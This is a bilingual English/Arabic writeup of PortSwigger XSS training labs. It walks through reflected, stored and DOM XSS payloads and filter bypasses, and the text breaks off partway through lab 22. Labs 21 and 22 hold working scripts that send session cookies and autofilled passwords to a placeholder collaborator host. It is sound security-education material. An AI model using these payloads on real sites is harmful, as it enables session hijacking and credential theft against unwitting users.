# -PortSwigger-XSS-Labs-Full-Writeups
# 🛡️ PortSwigger XSS Labs — Full Writeups
### Cross-Site Scripting (XSS) — All Labs Solved | جميع المعامل محلولة

> **Arabic + English Bilingual Writeups | شرح باللغتين العربية والإنجليزية**
>
> All 20 XSS labs from [PortSwigger Web Security Academy](https://portswigger.net/web-security/cross-site-scripting) — Apprentice → Practitioner → Expert

---

## 📋 Table of Contents | فهرس المحتويات

| # | Lab | Level | Type |
|---|-----|-------|------|
| 01 | [Reflected XSS into HTML context with nothing encoded](#lab-01) | 🟢 Apprentice | Reflected |
| 02 | [Stored XSS into HTML context with nothing encoded](#lab-02) | 🟢 Apprentice | Stored |
| 03 | [DOM XSS in document.write sink using source location.search](#lab-03) | 🟢 Apprentice | DOM |
| 04 | [DOM XSS in innerHTML sink using source location.search](#lab-04) | 🟢 Apprentice | DOM |
| 05 | [DOM XSS in jQuery anchor href attribute sink using location.search source](#lab-05) | 🟢 Apprentice | DOM |
| 06 | [DOM XSS in jQuery selector sink using a hashchange event](#lab-06) | 🟢 Apprentice | DOM |
| 07 | [Reflected XSS into attribute with angle brackets HTML-encoded](#lab-07) | 🟢 Apprentice | Reflected |
| 08 | [Stored XSS into anchor href attribute with double quotes HTML-encoded](#lab-08) | 🟢 Apprentice | Stored |
| 09 | [Reflected XSS into a JavaScript string with angle brackets HTML encoded](#lab-09) | 🟢 Apprentice | Reflected |
| 10 | [DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded](#lab-10) | 🔵 Practitioner | DOM |
| 11 | [Reflected DOM XSS](#lab-11) | 🔵 Practitioner | DOM |
| 12 | [Stored DOM XSS](#lab-12) | 🔵 Practitioner | DOM |
| 13 | [Reflected XSS into HTML context with most tags and attributes blocked](#lab-13) | 🔵 Practitioner | Reflected |
| 14 | [Reflected XSS into HTML context with all tags blocked except custom ones](#lab-14) | 🔵 Practitioner | Reflected |
| 15 | [Reflected XSS with some SVG markup allowed](#lab-15) | 🔵 Practitioner | Reflected |
| 16 | [Reflected XSS in canonical link tag](#lab-16) | 🔵 Practitioner | Reflected |
| 17 | [Reflected XSS into a JavaScript string with single quote and backslash escaped](#lab-17) | 🔵 Practitioner | Reflected |
| 18 | [Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped](#lab-18) | 🔵 Practitioner | Reflected |
| 19 | [Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped](#lab-19) | 🔵 Practitioner | Stored |
| 20 | [Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped](#lab-20) | 🔵 Practitioner | Reflected |
| 21 | [Exploiting cross-site scripting to steal cookies](#lab-21) | 🔵 Practitioner | Exploitation |
| 22 | [Exploiting cross-site scripting to capture passwords](#lab-22) | 🔵 Practitioner | Exploitation |
| 23 | [Exploiting XSS to bypass CSRF defenses](#lab-23) | 🔵 Practitioner | Exploitation |
| 24 | [DOM XSS in document.write sink using source location.search inside a select element](#lab-24) | 🔵 Practitioner | DOM |
| 25 | [Reflected XSS with AngularJS sandbox escape without strings](#lab-25) | 🔴 Expert | DOM |
| 26 | [Reflected XSS with AngularJS sandbox escape and CSP](#lab-26) | 🔴 Expert | DOM |
| 27 | [Reflected XSS with event handlers and href attributes blocked](#lab-27) | 🔴 Expert | Reflected |
| 28 | [Reflected XSS in a JavaScript URL with some characters blocked](#lab-28) | 🔴 Expert | Reflected |
| 29 | [Reflected XSS protected by very strict CSP, with dangling markup attack](#lab-29) | 🔵 Practitioner | CSP Bypass |
| 30 | [Reflected XSS protected by CSP, with CSP bypass](#lab-30) | 🔴 Expert | CSP Bypass |

---

## 🧠 What is XSS? | ما هو XSS؟

**English:** Cross-Site Scripting (XSS) is a client-side injection vulnerability where an attacker injects malicious scripts into web pages viewed by other users. There are three main types: **Reflected**, **Stored**, and **DOM-based**.

**عربي:** ثغرة XSS هي ثغرة حقن من جهة العميل، حيث يتمكن المهاجم من حقن كود JavaScript ضار في صفحات ويب يشاهدها مستخدمون آخرون. وتنقسم لثلاثة أنواع رئيسية: **Reflected** و **Stored** و **DOM-based**.

---

---

<a name="lab-01"></a>
## Lab 01 — Reflected XSS into HTML context with nothing encoded
**Level:** 🟢 Apprentice | **Type:** Reflected XSS

### 🇬🇧 English
**What's happening:** The search functionality reflects user input directly into the HTML response without any encoding or sanitization.

**Goal:** Inject a script that calls `alert()`.

**Steps:**
1. Open the lab and go to the search box.
2. Type a simple XSS payload into the search field.
3. Submit the form — the payload gets reflected in the HTML response.

**Payload:**
```html
<script>alert(1)</script>
```

**Why it works:** The application takes the search query and puts it directly inside the HTML page. Since there's no encoding, the browser interprets the `<script>` tag as actual JavaScript and executes it.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** خاصية البحث بتعكس اللي بيكتبه المستخدم مباشرةً في HTML من غير أي encoding أو تنقية.

**الهدف:** نحقن سكريبت يشغل `alert()`.

**الخطوات:**
1. افتح اللاب وروح لمربع البحث.
2. اكتب الـ payload في خانة البحث.
3. ابعت الـ form — الـ payload هيتعكس في الـ HTML.

**الـ Payload:**
```html
<script>alert(1)</script>
```

**ليه بتنجح؟** التطبيق بياخد نص البحث ويحطه مباشرةً جوه صفحة HTML. ومش في أي encoding، فالمتصفح بيفسر الـ `<script>` كـ JavaScript حقيقي وبينفذه.

---

<a name="lab-02"></a>
## Lab 02 — Stored XSS into HTML context with nothing encoded
**Level:** 🟢 Apprentice | **Type:** Stored XSS

### 🇬🇧 English
**What's happening:** A blog comment feature stores user input in the database and renders it on the page without encoding.

**Goal:** Submit a comment containing a script — every user who views the page will trigger the XSS.

**Steps:**
1. Go to any blog post and open the comment section.
2. In the comment body, enter the payload.
3. Submit the comment.
4. Navigate back to the post — the script executes for every visitor.

**Payload:**
```html
<script>alert(1)</script>
```

**Why it works:** Unlike Reflected XSS (which requires the victim to click a crafted link), Stored XSS is persistent — the payload lives in the database and fires for every user who loads the page.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** خاصية التعليقات بتخزن مدخلات المستخدم في الـ database وبتعرضها في الصفحة من غير encoding.

**الهدف:** نحط تعليق فيه سكريبت — كل مستخدم يفتح الصفحة هيشغل الـ XSS.

**الخطوات:**
1. روح لأي بوست وافتح خانة التعليقات.
2. في متن التعليق، اكتب الـ payload.
3. ابعت التعليق.
4. ارجع للبوست — السكريبت هينفذ لكل زائر.

**الـ Payload:**
```html
<script>alert(1)</script>
```

**ليه بتنجح؟** على عكس Reflected XSS اللي محتاج الضحية تضغط على لينك مخصوص، الـ Stored XSS دايمة — الـ payload محفوظة في الـ database وبتشتغل مع كل مستخدم يفتح الصفحة.

---

<a name="lab-03"></a>
## Lab 03 — DOM XSS in `document.write` sink using source `location.search`
**Level:** 🟢 Apprentice | **Type:** DOM XSS

### 🇬🇧 English
**What's happening:** JavaScript on the page reads `location.search` (the URL query string) and passes it to `document.write()` — a dangerous sink that writes raw HTML into the DOM.

**Goal:** Break out of the existing HTML context and execute a script.

**Steps:**
1. Search for something, notice the search term appears in a `<script>` block via `document.write`.
2. Inject a payload that closes the existing tag and injects a new one.

**Payload:**
```html
"><svg onload=alert(1)>
```

**Why it works:** `document.write()` inserts content directly into the DOM as raw HTML. By injecting `">` we close the existing `<img src="...">` tag, then the `<svg onload=...>` fires `alert()` when the SVG element loads.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** JavaScript في الصفحة بتقرأ `location.search` (query string في الـ URL) وبتبعته لـ `document.write()` — وده sink خطير بيكتب HTML خام جوه الـ DOM.

**الهدف:** نخرج من الـ HTML context الحالي وننفذ سكريبت.

**الخطوات:**
1. ابحث عن حاجة، لاحظ إن كلمة البحث بتظهر في `<script>` block عن طريق `document.write`.
2. حقن payload يقفل الـ tag الموجود ويحقن واحد جديد.

**الـ Payload:**
```html
"><svg onload=alert(1)>
```

**ليه بتنجح؟** `document.write()` بتحط المحتوى مباشرةً في الـ DOM كـ HTML خام. بحقن `">` بنقفل الـ `<img src="...">` الموجود، وبعدين `<svg onload=...>` بيشغل `alert()` لما عنصر SVG يتحمل.

---

<a name="lab-04"></a>
## Lab 04 — DOM XSS in `innerHTML` sink using source `location.search`
**Level:** 🟢 Apprentice | **Type:** DOM XSS

### 🇬🇧 English
**What's happening:** A script reads the search query from `location.search` and assigns it to an element's `innerHTML` property.

**Goal:** Inject HTML that executes JavaScript through `innerHTML`.

**Note:** `innerHTML` does not execute `<script>` tags, so we use event-handler-based payloads instead.

**Payload:**
```html
<img src=x onerror=alert(1)>
```

**Why it works:** `innerHTML` parses HTML but ignores `<script>` tags for security reasons. However, it does process event handlers like `onerror`. When the browser tries to load the fake image (`src=x`) and fails, `onerror` fires and executes `alert(1)`.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** سكريبت بيقرأ نص البحث من `location.search` وبيحطه في `innerHTML` لعنصر معين.

**الهدف:** نحقن HTML ينفذ JavaScript عن طريق `innerHTML`.

**ملاحظة:** `innerHTML` مش بتنفذ `<script>` tags، فبنستخدم event handlers بدلها.

**الـ Payload:**
```html
<img src=x onerror=alert(1)>
```

**ليه بتنجح؟** `innerHTML` بتـparse HTML بس بتتجاهل `<script>` لأسباب أمنية. لكنها بتشتغل مع event handlers زي `onerror`. لما المتصفح يحاول يحمل الصورة الوهمية (`src=x`) ويفشل، `onerror` بتشتغل وبتنفذ `alert(1)`.

---

<a name="lab-05"></a>
## Lab 05 — DOM XSS in jQuery anchor `href` attribute sink using `location.search` source
**Level:** 🟢 Apprentice | **Type:** DOM XSS

### 🇬🇧 English
**What's happening:** jQuery reads a value from `location.search` and sets it as the `href` attribute of a link (`<a>` tag).

**Goal:** Inject a `javascript:` URI to execute code when the link is clicked.

**Steps:**
1. Notice the "back" link's `href` is controlled by a URL parameter (e.g., `?returnPath=/`).
2. Replace the parameter value with a `javascript:` payload.

**URL:**
```
?returnPath=javascript:alert(document.cookie)
```

**Payload (in href):**
```
javascript:alert(document.cookie)
```

**Why it works:** Setting `href` to a `javascript:` URI means clicking the link executes JavaScript instead of navigating. jQuery's `.attr('href', value)` doesn't sanitize `javascript:` URIs.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** jQuery بتقرأ قيمة من `location.search` وبتحطها كـ `href` attribute لـ link (`<a>` tag).

**الهدف:** نحقن `javascript:` URI علشان ينفذ كود لما اللينك يتضغط.

**الخطوات:**
1. لاحظ إن الـ `href` بتاع لينك "back" متحكم فيه بـ URL parameter (مثلاً `?returnPath=/`).
2. استبدل قيمة الـ parameter بـ `javascript:` payload.

**الـ URL:**
```
?returnPath=javascript:alert(document.cookie)
```

**ليه بتنجح؟** لما الـ `href` بيبقى `javascript:` URI، الضغط على اللينك بينفذ JavaScript بدل ما يفتح صفحة. jQuery مش بتنقي `javascript:` URIs في `.attr('href', value)`.

---

<a name="lab-06"></a>
## Lab 06 — DOM XSS in jQuery selector sink using a hashchange event
**Level:** 🟢 Apprentice | **Type:** DOM XSS

### 🇬🇧 English
**What's happening:** The page uses jQuery to scroll to a heading matching the URL hash (`location.hash`). The hash value is passed directly to `$()` — the jQuery selector — which can execute HTML if it starts with `<`.

**Goal:** Deliver an exploit via an iframe that changes the hash to an XSS payload.

**Exploit (host on exploit server):**
```html
<iframe src="https://LAB-ID.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>
```

**Why it works:** jQuery's `$()` selector, when given a string starting with `<`, treats it as HTML and injects it into the DOM. The iframe's `onload` appends a malicious tag to the hash, triggering `onerror` when the image fails to load.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** الصفحة بتستخدم jQuery تعمل scroll لعنوان يطابق الـ hash في الـ URL (`location.hash`). قيمة الـ hash بتتبعت مباشرةً لـ `$()` — jQuery selector — اللي ممكن ينفذ HTML لو بدأت بـ `<`.

**الهدف:** نوصل exploit عن طريق iframe بيغير الـ hash لـ XSS payload.

**الـ Exploit (اتحطه على exploit server):**
```html
<iframe src="https://LAB-ID.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>
```

**ليه بتنجح؟** jQuery `$()` لما بتاخد string تبدأ بـ `<`، بتتعامل معاها كـ HTML وبتحطها في الـ DOM. الـ `onload` بتاع الـ iframe بيضيف tag ضار للـ hash، وده بيشغل `onerror` لما الصورة تفشل في التحميل.

---

<a name="lab-07"></a>
## Lab 07 — Reflected XSS into attribute with angle brackets HTML-encoded
**Level:** 🟢 Apprentice | **Type:** Reflected XSS

### 🇬🇧 English
**What's happening:** The search term is reflected inside an HTML attribute (e.g., `value="SEARCH_TERM"`). Angle brackets `<>` are HTML-encoded, preventing tag injection. But we can break out of the attribute value and inject an event handler.

**Payload:**
```
" onmouseover="alert(1)
```

**Result in HTML:**
```html
<input value="" onmouseover="alert(1)">
```

**Why it works:** By injecting `"` we close the `value` attribute, then add a new event handler `onmouseover`. When the user moves their mouse over the element, `alert(1)` fires.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** كلمة البحث بتتعكس جوه HTML attribute (مثلاً `value="SEARCH_TERM"`). الـ angle brackets `<>` متعملهالها HTML-encoding، وده بيمنع حقن tags. بس ممكن نخرج من الـ attribute ونحقن event handler.

**الـ Payload:**
```
" onmouseover="alert(1)
```

**النتيجة في HTML:**
```html
<input value="" onmouseover="alert(1)">
```

**ليه بتنجح؟** بحقن `"` بنقفل الـ `value` attribute، وبعدين بنضيف event handler جديد `onmouseover`. لما المستخدم يحرك الماوس على العنصر، `alert(1)` بيشتغل.

---

<a name="lab-08"></a>
## Lab 08 — Stored XSS into anchor `href` attribute with double quotes HTML-encoded
**Level:** 🟢 Apprentice | **Type:** Stored XSS

### 🇬🇧 English
**What's happening:** The "website" field in a comment form is stored and rendered as an `href` attribute. Double quotes are HTML-encoded, but `javascript:` URIs still work.

**Payload (in website field):**
```
javascript:alert(1)
```

**Why it works:** The website input gets placed directly into `href`. Since there's no check for `javascript:` URIs (only double quotes are encoded), clicking "your name" on the comment fires the XSS.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** حقل "website" في فورم التعليقات بيتخزن ويتعرض كـ `href` attribute. الـ double quotes متعملهالها HTML-encoding، بس `javascript:` URIs لسه شغالة.

**الـ Payload (في حقل الـ website):**
```
javascript:alert(1)
```

**ليه بتنجح؟** الـ website input بيتحط مباشرةً في الـ `href`. ومفيش فحص لـ `javascript:` URIs (بس الـ double quotes متـencode)، فالضغط على اسمك في التعليق بيشغل الـ XSS.

---

<a name="lab-09"></a>
## Lab 09 — Reflected XSS into a JavaScript string with angle brackets HTML encoded
**Level:** 🟢 Apprentice | **Type:** Reflected XSS

### 🇬🇧 English
**What's happening:** The search term is reflected inside a JavaScript string: `var searchTerms = 'USER_INPUT';`. Angle brackets are encoded, but single quotes are not.

**Payload:**
```
'-alert(1)-'
```

**Result in JS:**
```javascript
var searchTerms = ''-alert(1)-'';
```

**Why it works:** The single quote breaks out of the string, `-alert(1)-` executes as a valid JS expression, then the trailing `'` closes the syntax cleanly.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** كلمة البحث بتتعكس جوه JavaScript string: `var searchTerms = 'USER_INPUT';`. الـ angle brackets متـencode، بس الـ single quotes لأ.

**الـ Payload:**
```
'-alert(1)-'
```

**النتيجة في JS:**
```javascript
var searchTerms = ''-alert(1)-'';
```

**ليه بتنجح؟** الـ single quote بتخرج من الـ string، وبعدين `-alert(1)-` بتتنفذ كـ JS expression صحيح، والـ `'` الأخيرة بتقفل الـ syntax بشكل نظيف.

---

<a name="lab-10"></a>
## Lab 10 — DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded
**Level:** 🔵 Practitioner | **Type:** DOM XSS

### 🇬🇧 English
**What's happening:** The page uses AngularJS (`ng-app`). Angular evaluates expressions inside `{{ }}` in the DOM. Even though `<>` and `"` are encoded, AngularJS templates are processed client-side.

**Payload:**
```
{{constructor.constructor('alert(1)')()}}
```

**Why it works:** AngularJS evaluates template expressions in the DOM. `{{...}}` is Angular's template syntax. `constructor.constructor` references the `Function` constructor, allowing us to execute arbitrary JS without using any blocked characters.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** الصفحة بتستخدم AngularJS (`ng-app`). Angular بيقيّم expressions جوه `{{ }}` في الـ DOM. رغم إن `<>` و `"` متـencode، إلا إن AngularJS templates بتتحسب client-side.

**الـ Payload:**
```
{{constructor.constructor('alert(1)')()}}
```

**ليه بتنجح؟** AngularJS بيقيّم template expressions في الـ DOM. `{{...}}` هي Angular template syntax. `constructor.constructor` بيوصل لـ `Function` constructor، وده بيخلينا ننفذ JS اعتباطي من غير ما نستخدم أي حروف محجوبة.

---

<a name="lab-11"></a>
## Lab 11 — Reflected DOM XSS
**Level:** 🔵 Practitioner | **Type:** DOM XSS

### 🇬🇧 English
**What's happening:** The server returns search results in JSON, and a client-side script uses `eval()` to process the response. The JSON is reflected in the response body and passed to `eval()`.

**Payload:**
```
\"-alert(1)}//
```

**Why it works:** The backslash `\` escapes the closing quote in the JSON, which causes `alert(1)` to be interpreted as JavaScript when passed to `eval()`. The `}//` closes the JSON object and comments out the rest.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** السيرفر بيرجع نتايج البحث كـ JSON، وسكريبت client-side بيستخدم `eval()` يعالج الـ response. الـ JSON بيتعكس في الـ response body وبيتبعت لـ `eval()`.

**الـ Payload:**
```
\"-alert(1)}//
```

**ليه بتنجح؟** الـ backslash `\` بتعمل escape لإغلاق الـ quote في الـ JSON، وده بيخلي `alert(1)` تتفسر كـ JavaScript لما تتبعت لـ `eval()`. الـ `}//` بيقفل الـ JSON object ويعمل comment للباقي.

---

<a name="lab-12"></a>
## Lab 12 — Stored DOM XSS
**Level:** 🔵 Practitioner | **Type:** DOM XSS

### 🇬🇧 English
**What's happening:** Comments are stored and later rendered using a JavaScript function that replaces `<` and `>` with their HTML entities. However, the replacement only replaces the **first** occurrence, allowing further injection.

**Payload:**
```html
<><img src=1 onerror=alert(1)>
```

**Why it works:** The sanitizer replaces the first `<>` pair, but leaves the rest intact. The second `<img onerror=...>` bypasses the filter and executes when the image fails to load.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** التعليقات بتتخزن وبعدين بتتعرض باستخدام JavaScript function بتستبدل `<` و `>` بـ HTML entities. بس الاستبدال بيشتغل على **أول** حالة بس، وده بيسمح بحقن إضافي.

**الـ Payload:**
```html
<><img src=1 onerror=alert(1)>
```

**ليه بتنجح؟** الـ sanitizer بيستبدل أول `<>` pair، بس بيسيب الباقي سليم. التاني `<img onerror=...>` بيتخطى الـ filter وبينفذ لما الصورة تفشل في التحميل.

---

<a name="lab-13"></a>
## Lab 13 — Reflected XSS into HTML context with most tags and attributes blocked
**Level:** 🔵 Practitioner | **Type:** Reflected XSS (WAF Bypass)

### 🇬🇧 English
**What's happening:** A WAF blocks most HTML tags and event handlers. We need to find what's still allowed using Burp Intruder to fuzz.

**Steps:**
1. Use Burp Intruder with PortSwigger's XSS cheat sheet tags list to find allowed tags.
2. Find that `<body>` is allowed.
3. Fuzz for allowed events on `<body>`.
4. Find `onresize` is allowed.
5. Deliver via iframe that auto-resizes.

**Payload (on exploit server):**
```html
<iframe src="https://LAB-ID.web-security-academy.net/?search=<body onresize=print()>" onload="this.style.width='100px'">
```

**Why it works:** The WAF blocks common tags like `<script>` and `<img>`, but misses `<body onresize>`. The iframe triggers `onresize` by changing its own width on load.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** WAF بيحجب معظم HTML tags وevent handlers. محتاجين نلاقي اللي لسه مسموح بيه عن طريق Burp Intruder.

**الخطوات:**
1. استخدم Burp Intruder مع قائمة tags من XSS cheat sheet بتاعة PortSwigger تلاقي الـ tags المسموحة.
2. لاقي إن `<body>` مسموحة.
3. Fuzz على events المسموحة على `<body>`.
4. لاقي إن `onresize` مسموحة.
5. وصّل عن طريق iframe بيغير حجمه تلقائياً.

**الـ Payload (على exploit server):**
```html
<iframe src="https://LAB-ID.web-security-academy.net/?search=<body onresize=print()>" onload="this.style.width='100px'">
```

**ليه بتنجح؟** الـ WAF بيحجب tags شائعة زي `<script>` و `<img>`، بس بيفوته `<body onresize>`. الـ iframe بيشغل `onresize` بتغيير عرضه لما يتحمل.

---

<a name="lab-14"></a>
## Lab 14 — Reflected XSS into HTML context with all tags blocked except custom ones
**Level:** 🔵 Practitioner | **Type:** Reflected XSS (Custom Tags)

### 🇬🇧 English
**What's happening:** All standard HTML tags are blocked. But custom (non-standard) tags are allowed.

**Payload:**
```html
<xss id=x onfocus=alert(document.cookie) tabindex=1>#x
```

**Full URL:**
```
/?search=<xss id=x onfocus=alert(document.cookie) tabindex=1>
```
With `#x` in the hash to auto-focus the element.

**Why it works:** Custom tags aren't blocked by the WAF. By giving the element an `id`, making it focusable with `tabindex`, and using `onfocus`, we trigger the payload when the browser auto-focuses via the `#x` hash fragment.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** كل HTML tags المعيارية محجوبة. بس custom tags (غير معيارية) مسموحة.

**الـ Payload:**
```html
<xss id=x onfocus=alert(document.cookie) tabindex=1>#x
```

**الـ URL الكامل:**
```
/?search=<xss id=x onfocus=alert(document.cookie) tabindex=1>
```
مع `#x` في الـ hash علشان العنصر يتـfocus تلقائياً.

**ليه بتنجح؟** الـ custom tags مش محجوبة من الـ WAF. بنديها `id`، وبنخليها قابلة للـ focus بـ `tabindex`، ونستخدم `onfocus`، وبكده الـ payload بيشتغل لما المتصفح يعمل auto-focus عن طريق الـ `#x` hash fragment.

---

<a name="lab-15"></a>
## Lab 15 — Reflected XSS with some SVG markup allowed
**Level:** 🔵 Practitioner | **Type:** Reflected XSS (SVG)

### 🇬🇧 English
**What's happening:** The WAF blocks most tags but allows some SVG elements. SVG supports JavaScript event handlers.

**Payload:**
```html
<svg><animatetransform onbegin=alert(1)>
```

**Why it works:** `<svg>` and `<animatetransform>` are in the WAF's allow-list. The `onbegin` event fires when the SVG animation begins, which happens immediately on page load.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** الـ WAF بيحجب معظم tags بس بيسمح ببعض SVG elements. SVG بيدعم JavaScript event handlers.

**الـ Payload:**
```html
<svg><animatetransform onbegin=alert(1)>
```

**ليه بتنجح؟** `<svg>` و `<animatetransform>` في قائمة المسموحات بتاعة الـ WAF. الـ `onbegin` event بيشتغل لما الـ SVG animation تبدأ، وده بيحصل فوراً لما الصفحة تتحمل.

---

<a name="lab-16"></a>
## Lab 16 — Reflected XSS in canonical link tag
**Level:** 🔵 Practitioner | **Type:** Reflected XSS

### 🇬🇧 English
**What's happening:** The page URL is reflected into a `<link rel="canonical" href="...">` tag in the `<head>`. We can inject attributes into this tag.

**Payload (in URL):**
```
?'accesskey='x'onclick='alert(1)
```

**Result:**
```html
<link rel="canonical" href="https://..." accesskey='x' onclick='alert(1)'>
```

**Why it works:** By injecting `accesskey` and `onclick`, pressing `Alt+Shift+X` (Chrome) or `Shift+Esc+X` (Firefox) activates the access key and fires `onclick`.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** الـ URL بتاع الصفحة بيتعكس في `<link rel="canonical" href="...">` tag في الـ `<head>`. ممكن نحقن attributes في الـ tag ده.

**الـ Payload (في الـ URL):**
```
?'accesskey='x'onclick='alert(1)
```

**النتيجة:**
```html
<link rel="canonical" href="https://..." accesskey='x' onclick='alert(1)'>
```

**ليه بتنجح؟** بحقن `accesskey` و `onclick`، الضغط على `Alt+Shift+X` (Chrome) أو `Shift+Esc+X` (Firefox) بيشغل الـ access key وبيطلق `onclick`.

---

<a name="lab-17"></a>
## Lab 17 — Reflected XSS into a JavaScript string with single quote and backslash escaped
**Level:** 🔵 Practitioner | **Type:** Reflected XSS

### 🇬🇧 English
**What's happening:** Input is reflected inside a JS string. Single quotes `'` are escaped to `\'` and backslashes `\` to `\\`. But we can break out using `</script>` to close the script block.

**Payload:**
```
</script><script>alert(1)</script>
```

**Why it works:** The browser's HTML parser processes `</script>` before the JS engine. So injecting `</script>` terminates the current script block, even mid-string. Then we open a fresh `<script>` tag.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** الـ input بيتعكس جوه JS string. الـ single quotes `'` بتتـescape لـ `\'` والـ backslashes `\` لـ `\\`. بس ممكن نخرج باستخدام `</script>` نقفل الـ script block.

**الـ Payload:**
```
</script><script>alert(1)</script>
```

**ليه بتنجح؟** الـ HTML parser بتاع المتصفح بيعالج `</script>` قبل الـ JS engine. ففي حقن `</script>` بيوقف الـ script block الحالي، حتى لو في نص string. وبعدين بنفتح `<script>` tag جديد.

---

<a name="lab-18"></a>
## Lab 18 — Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped
**Level:** 🔵 Practitioner | **Type:** Reflected XSS

### 🇬🇧 English
**What's happening:** `<>`, `"` are HTML-encoded and `'` is escaped with `\`. But backslash itself is not escaped!

**Payload:**
```
\';alert(1)//
```

**What happens in the JS:**
```javascript
var x = '\'';alert(1)//';
```
→ `\'` becomes `\` + `'` (the backslash escapes the injected backslash, leaving the quote to break the string).

**Why it works:** By injecting `\` before our `'`, we escape the application's own backslash, so the single quote successfully terminates the string.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** `<>` و `"` متـHTML-encoded والـ `'` متـescape بـ `\`. بس الـ backslash نفسه مش متـescape!

**الـ Payload:**
```
\';alert(1)//
```

**ليه بتنجح؟** بحقن `\` قبل `'` بتاعنا، بنعمل escape للـ backslash اللي حطه التطبيق، وبكده الـ single quote بتقدر تقفل الـ string بنجاح.

---

<a name="lab-19"></a>
## Lab 19 — Stored XSS into `onclick` event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped
**Level:** 🔵 Practitioner | **Type:** Stored XSS

### 🇬🇧 English
**What's happening:** The website field in comments is placed into an `onclick` attribute. `<>`, `"`, `'`, and `\` are all escaped. But HTML entities inside event handlers get decoded by the browser before JS execution!

**Payload (in website field):**
```
http://foo?&apos;-alert(1)-&apos;
```

**Why it works:** `&apos;` is the HTML entity for `'`. When the browser renders the `onclick` attribute, it decodes HTML entities first, turning `&apos;` into `'`. This breaks out of the string context inside the event handler.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** حقل الـ website في التعليقات بيتحط في `onclick` attribute. `<>` و `"` و `'` و `\` كلهم متـescape. بس HTML entities جوه event handlers بتتـdecode من المتصفح قبل تنفيذ JS!

**الـ Payload (في حقل الـ website):**
```
http://foo?&apos;-alert(1)-&apos;
```

**ليه بتنجح؟** `&apos;` هو HTML entity لـ `'`. لما المتصفح يرندر الـ `onclick` attribute، بيـdecode HTML entities الأول، فـ `&apos;` بتبقى `'`. وده بيخرج من الـ string context جوه الـ event handler.

---

<a name="lab-20"></a>
## Lab 20 — Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped
**Level:** 🔵 Practitioner | **Type:** Reflected XSS

### 🇬🇧 English
**What's happening:** Input is reflected inside a JavaScript template literal (backtick string). All special characters are Unicode-escaped. But `${}` template expressions still work!

**Payload:**
```
${alert(1)}
```

**Why it works:** Inside a template literal, `${...}` is evaluated as a JavaScript expression regardless of any character escaping. We don't need any special characters — just `${}` syntax.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** الـ input بيتعكس جوه JavaScript template literal (backtick string). كل الـ special characters متـUnicode-escaped. بس `${}` template expressions لسه شغالة!

**الـ Payload:**
```
${alert(1)}
```

**ليه بتنجح؟** جوه template literal، `${...}` بتتقيّم كـ JavaScript expression بغض النظر عن أي character escaping. مش محتاجين أي special characters — بس `${}` syntax.

---

<a name="lab-21"></a>
## Lab 21 — Exploiting cross-site scripting to steal cookies
**Level:** 🔵 Practitioner | **Type:** XSS Exploitation

### 🇬🇧 English
**What's happening:** A stored XSS vulnerability exists in a blog comment. We exploit it to steal the session cookie of any user who views the comment (simulated by a bot).

**Payload:**
```html
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
  method: 'POST',
  mode: 'no-cors',
  body: document.cookie
});
</script>
```

**Steps:**
1. Open Burp Collaborator and copy your subdomain.
2. Post the payload as a comment.
3. Wait for the bot to view the post — the cookie is sent to your Collaborator.
4. Use the stolen cookie to hijack the session.

**Why it works:** `document.cookie` contains the session cookie. `fetch()` sends it to our server. Since `HttpOnly` is not set, JS can read the cookie.

---

### 🇪🇬 عربي
**إيه اللي بيحصل:** في ثغرة stored XSS في تعليقات المدونة. بنستغلها نسرق session cookie لأي مستخدم يشوف التعليق (محاكاة بـ bot).

**الـ Payload:**
```html
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
  method: 'POST',
  mode: 'no-cors',
  body: document.cookie
});
</script>
```

**الخطوات:**
1. افتح Burp Collaborator وانسخ subdomain بتاعك.
2. ابعت الـ payload كتعليق.
3. استنى الـ bot يشوف البوست — الـ cookie هتتبعت لـ Collaborator بتاعك.
4. استخدم الـ cookie المسروقة تعمل session hijacking.

**ليه بتنجح؟** `document.cookie` فيها الـ session cookie. `fetch()` بتبعتها لـ server بتاعنا. لأن `HttpOnly` مش مضبوطة، JS تقدر تقرأ الـ cookie.

---

<a name="lab-22"></a>
## Lab 22 — Exploiting cross-site scripting to capture passwords
**Level:** 🔵 Practitioner | **Type:** XSS Exploitation

### 🇬🇧 English
**What's happening:** We exploit stored XSS to inject a fake login form. A password manager or the browser auto-fills credentials, which we then exfiltrate.

**Payload:**
```html
<input name=username id=username>
<input type=password name=password onchange="
  if(this.value.length)
    fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
      method:'POST',
      mode:'no-cors',
      body:username.value+':'+this.value
    });
">
```

**Why it works:** The browser's password manager auto-fills the injected form fields. When the password field changes (auto-fill triggers `onchange`), credentials are sent to our server.

---

### 🇪🇬 عربي
